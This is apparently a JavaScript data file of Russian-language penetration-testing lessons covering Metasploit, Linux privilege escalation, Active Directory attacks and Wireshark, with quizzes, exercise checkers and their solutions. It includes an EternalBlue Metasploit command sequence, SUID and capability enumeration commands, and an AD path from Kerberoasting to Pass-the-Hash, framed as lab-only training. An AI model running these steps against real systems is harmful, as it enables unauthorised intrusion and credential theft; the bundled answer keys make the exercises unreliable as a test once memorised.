// Ещё полные уроки по инструментам и темам
{const X=String.raw;LESSONS.push(
{id:'metasploit-basics',t:'Metasploit: базовый полный разбор',goal:'Поймёте, как устроен Metasploit и как им пользоваться для эксплуатации в лаборатории.',
s:'Metasploit — фреймворк для эксплуатации. Он не заменяет понимание уязвимости, но сильно ускоряет проверку и получение доступа в контролируемой среде.',
body:X`<p>Основные части:</p>
<ul>
<li><b>msfconsole</b> — главная консоль.</li>
<li><b>exploit</b> — модуль, который использует уязвимость.</li>
<li><b>payload</b> — то, что выполняется после успеха (shell, meterpreter и т.д.).</li>
<li><b>auxiliary</b> — сканеры, брут, сбор информации.</li>
<li><b>post</b> — действия после получения доступа.</li>
</ul>
<h3>Типичный порядок</h3>
<ol>
<li><code>search имя_уязвимости</code></li>
<li><code>use exploit/...</code></li>
<li><code>show options</code> → задать RHOSTS, LHOST и т.д.</li>
<li><code>set payload ...</code></li>
<li><code>exploit</code> или <code>run</code></li>
</ol>
<p>Meterpreter: sysinfo, getuid, hashdump, upload/download, shell.</p>
<p>Только в лаборатории или с разрешением.</p>`,
dig:X`<p>Полезное:</p>
<ul>
<li><code>search cve:2021</code> или <code>search type:exploit</code></li>
<li><code>info</code> — описание модуля</li>
<li><code>sessions -l</code> / <code>sessions -i 1</code></li>
<li><code>background</code> — выйти из сессии, не закрывая</li>
</ul>`,
err:['Запускать на продакшене без разрешения.','Не проверять options.','Забывать LHOST.','Не сохранять доказательства.'],
sum:['search → use → set → exploit.','Meterpreter удобен для пост-эксплуатации.','Только в рамках scope.'],
ex:{q:'Пример последовательности.',code:X`search ms17
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.0.0.10
set LHOST 10.0.0.5
exploit`},
task:{q:'Напишите функцию <code>msf_steps()</code> с основными шагами.',
start:X`def msf_steps():
    return []`,
check:X`assert len(msf_steps()) >= 4`,
sol:X`def msf_steps():
    return ["search", "use", "set options", "exploit"]`},
quiz:[['Что такое payload?',['Уязвимость','Код после эксплуатации','Сканер'],1,''],['Зачем LHOST?',['Адрес цели','Куда придёт обратное соединение','Порт'],1,''],['Meterpreter — это?',['Сканер','Продвинутый payload','База'],1,'']],
hw:'В лаборатории найдите один модуль через search и посмотрите его options.',
ref:[['msfconsole','Консоль Metasploit.'],['Payload','Код после успеха.'],['Meterpreter','Интерактивная оболочка.'],['RHOSTS','Цель.'],['LHOST','Адрес атакующего.']]}
,
{id:'linux-privesc-complete',t:'Повышение привилегий в Linux: полный разбор',goal:'Систематически искать пути к root после получения обычного пользователя.',
s:'Обычный доступ — только начало. Дальше проверяют повторяющийся набор мест.',
body:X`<p>Порядок проверки:</p>
<ul>
<li><code>sudo -l</code> — что можно от root.</li>
<li>SUID: <code>find / -perm -4000 -type f 2>/dev/null</code></li>
<li>Capabilities: <code>getcap -r / 2>/dev/null</code></li>
<li>Cron и таймеры от root.</li>
<li>Записываемые конфиги и службы.</li>
<li>Пароли в истории и файлах.</li>
<li>Docker/LXD socket, NFS.</li>
</ul>
<p>Помощники: linpeas, pspy, GTFOBins.</p>`,
dig:X`<p>Частые случаи: sudo NOPASSWD на vim/find/less, SUID на нестандартных бинарниках, записываемый cron, доступный docker.sock.</p>`,
err:['Сразу искать эксплойт ядра.','Не смотреть sudo -l.','Не документировать путь.'],
sum:['sudo -l и SUID первыми.','linpeas помогает, но читать надо самому.','Документировать.'],
ex:{q:'Базовые проверки.',code:X`sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null`},
task:{q:'Функция со списком проверок.',
start:X`def checks():
    return []`,
check:X`assert len(checks()) >= 3`,
sol:X`def checks():
    return ["sudo -l", "SUID", "cron"]`},
quiz:[['Что смотреть первым?',['Ядро','sudo -l','Только порты'],1,''],['SUID означает?',['Запись','Выполнение с правами владельца','Сеть'],1,'']],
hw:'В учебной машине выполните sudo -l и поиск SUID.',
ref:[['SUID','Выполнение от владельца.'],['linpeas','Автопоиск.'],['GTFOBins','Как получить shell из команды.']]}
,
{id:'ad-attacks-basics',t:'Атаки на Active Directory: базовый разбор',goal:'Основные техники после получения пользователя в домене.',
s:'AD — центр корпоративной сети. Дальше идут стандартные пути разведки и эскалации.',
body:X`<p>Основные техники:</p>
<ul>
<li>Разведка: BloodHound + SharpHound</li>
<li>Kerberoasting и AS-REP Roasting</li>
<li>Pass-the-Hash / Pass-the-Ticket</li>
<li>NTLM Relay (Responder)</li>
<li>Delegation и ACL abuse</li>
<li>Golden/Silver Ticket</li>
</ul>
<p>Инструменты: BloodHound, Impacket, Rubeus, CrackMapExec/NetExec, Mimikatz.</p>`,
dig:X`<p>Типично: собрать BloodHound → найти путь → Kerberoast или ACL → получить хеш → PtH до DA.</p>`,
err:['Действовать без BloodHound.','Запускать на продакшене.','Не документировать.'],
sum:['BloodHound показывает пути.','Kerberoasting и ACL частые.','Impacket + BloodHound — база.'],
ex:{q:'Идея сбора.',code:X`# В лаборатории
# SharpHound -c All
# Затем импорт в BloodHound`},
task:{q:'Список инструментов.',
start:X`def tools():
    return []`,
check:X`assert len(tools()) >= 2`,
sol:X`def tools():
    return ["BloodHound", "Impacket"]`},
quiz:[['BloodHound для чего?',['Брут','Граф путей атак','Скан портов'],1,''],['Kerberoasting — это?',['Фишинг','Оффлайн брут сервисного билета','DoS'],1,'']],
hw:'В учебной AD-лаборатории соберите данные для BloodHound.',
ref:[['BloodHound','Граф AD.'],['Kerberoasting','Атака на SPN.'],['Pass-the-Hash','Вход по NTLM-хешу.']]}
,
{id:'wireshark-basics',t:'Wireshark: разбор анализа трафика',goal:'Захватывать и фильтровать пакеты, находить нужное.',
s:'Без фильтров Wireshark — шум. С фильтрами — инструмент расследования.',
body:X`<p>Display-фильтры:</p>
<ul>
<li><code>ip.addr == 10.0.0.5</code></li>
<li><code>tcp.port == 443</code></li>
<li><code>http.request</code></li>
<li><code>dns</code></li>
<li><code>tcp.flags.syn==1 && tcp.flags.ack==0</code></li>
</ul>
<p>Follow → TCP Stream собирает весь диалог.</p>`,
dig:X`<p>Ищут необычный DNS, странные порты, открытые протоколы, признаки сканирования. HTTPS без ключей не читается.</p>`,
err:['Захват всего без фильтра.','Путать capture и display.','Анализировать чужой трафик без разрешения.'],
sum:['Display-фильтры главные.','Follow Stream полезен.','HTTPS шифрован.'],
ex:{q:'Фильтры.',code:X`dns
http.request.method == "POST"
ip.addr == 192.168.1.10`},
task:{q:'Список фильтров.',
start:X`def filters():
    return []`,
check:X`assert len(filters()) >= 2`,
sol:X`def filters():
    return ["ip.addr == 10.0.0.5", "dns"]`},
quiz:[['Follow TCP Stream делает?',['Экспорт','Собирает диалог соединения','Фильтр захвата'],1,''],['Почему не видно HTTPS?',['Баг','Шифрование','Нет root'],1,'']],
hw:'Захватите трафик и примените фильтр dns или http.',
ref:[['Display filter','Фильтр показа.'],['Follow Stream','Сборка потока.'],['tcpdump','Консольный захват.']]}
);
}